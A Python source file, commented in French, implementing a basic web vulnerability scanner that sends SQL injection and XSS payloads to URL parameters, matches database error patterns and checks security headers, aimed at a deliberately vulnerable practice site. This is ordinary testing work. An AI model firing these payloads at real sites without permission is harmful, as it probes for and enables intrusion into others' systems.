# Importation de la bibliothèque requests pour effectuer des requêtes HTTP
import requests
# Importation des outils pour parser et manipuler les URLs
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
# Importation des types pour les annotations
from typing import List, Dict
# Importation du module pour les expressions régulières
import re

# Classe principale pour scanner les vulnérabilités web
class WebVulnScanner:
    """Scanner de vulnérabilités web basiques"""
    
    # Constructeur qui initialise le scanner
    def __init__(self, target_url: str, timeout: int = 5):
        # Stocke l'URL cible à scanner
        self.target_url = target_url
        # Définit le timeout pour les requêtes HTTP (5 secondes par défaut)
        self.timeout = timeout
        # Liste qui stockera toutes les vulnérabilités trouvées
        self.vulnerabilities = []
        
        # Liste de payloads (charges) pour tester les injections SQL
        # Ces chaînes tentent de manipuler les requêtes SQL du serveur
        self.sql_payloads = [
            "' OR '1'='1",              # Tente de rendre une condition toujours vraie
            "' OR '1'='1' --",          # Idem avec commentaire SQL (ignore la suite)
            "' OR '1'='1' /*",          # Idem avec commentaire de style C
            "admin' --",                # Tente de se connecter comme admin
            "admin' #",                 # Idem avec commentaire MySQL
            "' UNION SELECT NULL--",    # Tente une attaque UNION SQL
            "1' AND '1'='1",            # Test de condition toujours vraie
            "1' AND '1'='2"             # Test de condition toujours fausse
        ]
        
        # Patterns d'expressions régulières pour détecter les erreurs SQL
        # Ces messages d'erreur indiquent une vulnérabilité SQL injection
        self.sql_errors = [
            r"SQL syntax.*MySQL",                # Erreur de syntaxe MySQL
            r"Warning.*mysql_.*",                # Avertissement MySQL
            r"valid MySQL result",               # Résultat MySQL invalide
            r"MySqlClient\.",                    # Client MySQL
            r"PostgreSQL.*ERROR",                # Erreur PostgreSQL
            r"Warning.*pg_.*",                   # Avertissement PostgreSQL
            r"valid PostgreSQL result",          # Résultat PostgreSQL invalide
            r"Npgsql\.",                         # Client .NET PostgreSQL
            r"Driver.*SQL.*Server",              # Driver SQL Server
            r"OLE DB.*SQL Server",               # OLE DB SQL Server
            r"SQLServer JDBC Driver",            # Driver JDBC SQL Server
            r"Microsoft SQL Native Client error",# Client natif SQL Server
            r"ODBC SQL Server Driver",           # Driver ODBC SQL Server
            r"SQLite/JDBCDriver",                # Driver JDBC SQLite
            r"SQLite.Exception",                 # Exception SQLite
            r"Oracle error",                     # Erreur Oracle
            r"Oracle.*Driver",                   # Driver Oracle
            r"Warning.*oci_.*",                  # Avertissement Oracle OCI
        ]
        
        # Liste de payloads pour tester les vulnérabilités XSS (Cross-Site Scripting)
        # Ces chaînes tentent d'injecter du code JavaScript dans la page
        self.xss_payloads = [
            "<script>alert('XSS')</script>",              # Script basique
            "<img src=x onerror=alert('XSS')>",           # Exploit via balise image
            "<svg/onload=alert('XSS')>",                  # Exploit via SVG
            "javascript:alert('XSS')",                    # Pseudo-protocole JavaScript
            "<body onload=alert('XSS')>",                 # Exploit via event handler
            "<iframe src=javascript:alert('XSS')>",       # Exploit via iframe
            "'><script>alert(String.fromCharCode(88,83,83))</script>"  # XSS encodé
        ]
    
    # Méthode qui teste les injections SQL sur une URL avec des paramètres
    def scan_sql_injection(self, url: str, params: Dict[str, str]) -> List[Dict]:
        """Test les injections SQL sur une URL avec paramètres"""
        # Liste qui contiendra les vulnérabilités SQL trouvées
        vulnerabilities = []
        
        # Affiche l'URL en cours de test
        print(f"\n[*] Test SQL Injection sur: {url}")
        
        # Boucle sur chaque paramètre de l'URL (ex: id, cat, user, etc.)
        for param_name in params.keys():
            # Affiche quel paramètre est testé
            print(f"  [*] Test du paramètre: {param_name}")
            
            # Teste chaque payload SQL sur ce paramètre
            for payload in self.sql_payloads:
                # Crée une copie des paramètres originaux
                test_params = params.copy()
                # Remplace la valeur du paramètre par le payload SQL
                test_params[param_name] = payload
                
                try:
                    # Envoie une requête GET avec les paramètres modifiés
                    response = requests.get(url, params=test_params, timeout=self.timeout)
                    
                    # Vérifie si la réponse contient des messages d'erreur SQL
                    for error_pattern in self.sql_errors:
                        # Recherche le pattern d'erreur dans le contenu de la réponse
                        # re.IGNORECASE : insensible à la casse (majuscules/minuscules)
                        if re.search(error_pattern, response.text, re.IGNORECASE):
                            # Crée un dictionnaire décrivant la vulnérabilité trouvée
                            vuln = {
                                'type': 'SQL Injection',        # Type de vulnérabilité
                                'url': url,                     # URL vulnérable
                                'parameter': param_name,        # Paramètre vulnérable
                                'payload': payload,             # Payload qui a fonctionné
                                'severity': 'HIGH',             # Sévérité : HAUTE
                                'evidence': error_pattern       # Preuve (pattern trouvé)
                            }
                            # Ajoute la vulnérabilité à la liste
                            vulnerabilities.append(vuln)
                            # Affiche une alerte
                            print(f"    [!] VULNÉRABILITÉ DÉTECTÉE!")
                            print(f"        Paramètre: {param_name}")
                            print(f"        Payload: {payload}")
                            # Sort de la boucle des patterns (une preuve suffit)
                            break
                    
                # Capture les erreurs de requête sans interrompre le scan
                except requests.RequestException as e:
                    print(f"    [-] Erreur de requête: {e}")
                    # Continue avec le prochain payload
                    continue
        
        # Retourne la liste de toutes les vulnérabilités SQL trouvées
        return vulnerabilities
    
    # Méthode qui teste les vulnérabilités XSS sur une URL avec paramètres
    def scan_xss(self, url: str, params: Dict[str, str]) -> List[Dict]:
        """Test les vulnérabilités XSS sur une URL avec paramètres"""
        # Liste pour stocker les vulnérabilités XSS trouvées
        vulnerabilities = []
        
        # Affiche l'URL en cours de test
        print(f"\n[*] Test XSS sur: {url}")
        
        # Boucle sur chaque paramètre de l'URL
        for param_name in params.keys():
            # Affiche le paramètre testé
            print(f"  [*] Test du paramètre: {param_name}")
            
            # Teste chaque payload XSS sur ce paramètre
            for payload in self.xss_payloads:
                # Copie les paramètres originaux
                test_params = params.copy()
                # Injecte le payload XSS dans le paramètre
                test_params[param_name] = payload
                
                try:
                    # Envoie la requête avec le payload XSS
                    response = requests.get(url, params=test_params, timeout=self.timeout)
                    
                    # Vérifie si le payload est reflété tel quel dans la réponse
                    # Si le payload apparaît sans encodage, la page est vulnérable
                    if payload in response.text:
                        # Crée un dictionnaire décrivant la vulnérabilité XSS
                        vuln = {
                            'type': 'Cross-Site Scripting (XSS)',  # Type de vuln
                            'url': url,                             # URL vulnérable
                            'parameter': param_name,                # Paramètre vulnérable
                            'payload': payload,                     # Payload qui a fonctionné
                            'severity': 'MEDIUM',                   # Sévérité : MOYENNE
                            'evidence': 'Payload reflété sans encodage'  # Preuve
                        }
                        # Ajoute à la liste des vulnérabilités
                        vulnerabilities.append(vuln)
                        # Affiche une alerte
                        print(f"    [!] VULNÉRABILITÉ XSS DÉTECTÉE!")
                        print(f"        Paramètre: {param_name}")
                        # Affiche les 50 premiers caractères du payload
                        print(f"        Payload reflété: {payload[:50]}...")
                        # Sort de la boucle (une preuve suffit)
                        break
                    
                # Capture les erreurs de requête
                except requests.RequestException as e:
                    print(f"    [-] Erreur de requête: {e}")
                    continue
        
        # Retourne toutes les vulnérabilités XSS trouvées
        return vulnerabilities
    
    # Méthode qui vérifie la présence des headers HTTP de sécurité
    def check_security_headers(self, url: str) -> List[Dict]:
        """Vérifie les headers de sécurité manquants"""
        # Liste pour stocker les headers manquants
        findings = []
        
        print(f"\n[*] Vérification des headers de sécurité...")
        
        try:
            # Envoie une requête GET simple à l'URL
            response = requests.get(url, timeout=self.timeout)
            # Récupère tous les headers de la réponse
            headers = response.headers
            
            # Dictionnaire des headers de sécurité recommandés
            # Clé = nom du header, Valeur = description de sa fonction
            security_headers = {
                'X-Frame-Options': 'Protection contre le clickjacking',
                'X-Content-Type-Options': 'Protection contre le MIME sniffing',
                'Strict-Transport-Security': 'Force HTTPS',
                'Content-Security-Policy': 'Protection XSS et injection',
                'X-XSS-Protection': 'Protection XSS navigateur'
            }
            
            # Vérifie chaque header de sécurité recommandé
            for header, description in security_headers.items():
                # Si le header n'est pas présent dans la réponse
                if header not in headers:
                    # Crée un dictionnaire décrivant le problème
                    finding = {
                        'type': 'Missing Security Header',  # Type de problème
                        'header': header,                   # Header manquant
                        'description': description,         # Description du header
                        'severity': 'LOW'                   # Sévérité : BASSE
                    }
                    # Ajoute à la liste des problèmes
                    findings.append(finding)
                    # Affiche le header manquant
                    print(f"  [-] Header manquant: {header} - {description}")
                else:
                    # Le header est présent, c'est une bonne pratique
                    print(f"  [+] Header présent: {header}")
        
        # Capture les erreurs de connexion
        except requests.RequestException as e:
            print(f"  [-] Erreur: {e}")
        
        # Retourne la liste des headers manquants
        return findings
    
    # Méthode principale qui lance tous les scans de vulnérabilités
    def run_full_scan(self):
        """Lance un scan complet"""
        # Affiche un en-tête de rapport
        print(f"{'='*60}")
        print(f"  SCAN DE VULNÉRABILITÉS WEB")
        print(f"  Target: {self.target_url}")
        print(f"{'='*60}")
        
        # Liste qui contiendra toutes les vulnérabilités trouvées
        all_vulns = []
        
        # Parse l'URL pour extraire ses composants
        parsed = urlparse(self.target_url)
        # Extrait les paramètres de la query string (ex: ?id=1&cat=2)
        params = parse_qs(parsed.query)
        
        # Convertit les listes de valeurs en valeurs simples
        # parse_qs retourne des listes, on prend le premier élément
        params = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}
        
        # Reconstruit l'URL de base sans les paramètres
        # Exemple: http://example.com/page.php?id=1 devient http://example.com/page.php
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        
        # Si l'URL contient des paramètres, on teste SQL et XSS
        if params:
            # Lance le scan SQL Injection
            sql_vulns = self.scan_sql_injection(base_url, params)
            # Ajoute les vulnérabilités SQL à la liste globale
            all_vulns.extend(sql_vulns)
            
            # Lance le scan XSS
            xss_vulns = self.scan_xss(base_url, params)
            # Ajoute les vulnérabilités XSS à la liste globale
            all_vulns.extend(xss_vulns)
        else:
            # Aucun paramètre détecté dans l'URL
            print("\n[!] Aucun paramètre détecté dans l'URL")
        
        # Vérifie les headers de sécurité (toujours, même sans paramètres)
        header_findings = self.check_security_headers(base_url)
        # Ajoute les problèmes de headers à la liste globale
        all_vulns.extend(header_findings)
        
        # Affiche un rapport final
        print(f"\n{'='*60}")
        print(f"  RAPPORT FINAL")
        print(f"{'='*60}")
        # Compte le nombre total de vulnérabilités
        print(f"Total de vulnérabilités trouvées: {len(all_vulns)}")
        
        # Compte les vulnérabilités par niveau de sévérité
        # sum() avec une condition compte combien de fois la condition est vraie
        high = sum(1 for v in all_vulns if v.get('severity') == 'HIGH')
        medium = sum(1 for v in all_vulns if v.get('severity') == 'MEDIUM')
        low = sum(1 for v in all_vulns if v.get('severity') == 'LOW')
        
        # Affiche les statistiques par sévérité
        print(f"  - HIGH: {high}")
        print(f"  - MEDIUM: {medium}")
        print(f"  - LOW: {low}")
        
        # Retourne la liste complète des vulnérabilités
        return all_vulns

# Point d'entrée du programme
if __name__ == "__main__":
    # AVERTISSEMENT IMPORTANT
    # Utilisez cet outil uniquement sur vos propres applications
    # ou avec une permission explicite du propriétaire
    
    # URL de test (site d'entraînement pour pentesters)
    # Ce site est spécialement conçu pour être testé légalement
    test_url = "http://testphp.vulnweb.com/listproducts.php?cat=1"
    
    # Crée une instance du scanner avec l'URL de test
    scanner = WebVulnScanner(test_url)
    # Lance le scan complet et stocke les résultats
    vulnerabilities = scanner.run_full_scan()
    
    # Affiche les détails des vulnérabilités critiques et moyennes
    print("\n" + "="*60)
    print("  DÉTAILS DES VULNÉRABILITÉS CRITIQUES")
    print("="*60)
    
    # Boucle sur toutes les vulnérabilités trouvées
    for vuln in vulnerabilities:
        # Filtre uniquement les vulnérabilités HIGH et MEDIUM
        if vuln.get('severity') in ['HIGH', 'MEDIUM']:
            # Affiche le type de vulnérabilité
            print(f"\n[!] {vuln['type']}")
            # Affiche tous les détails sauf le type (déjà affiché)
            for key, value in vuln.items():
                if key != 'type':
                    # Affiche chaque propriété de la vulnérabilité
                    print(f"    {key}: {value}")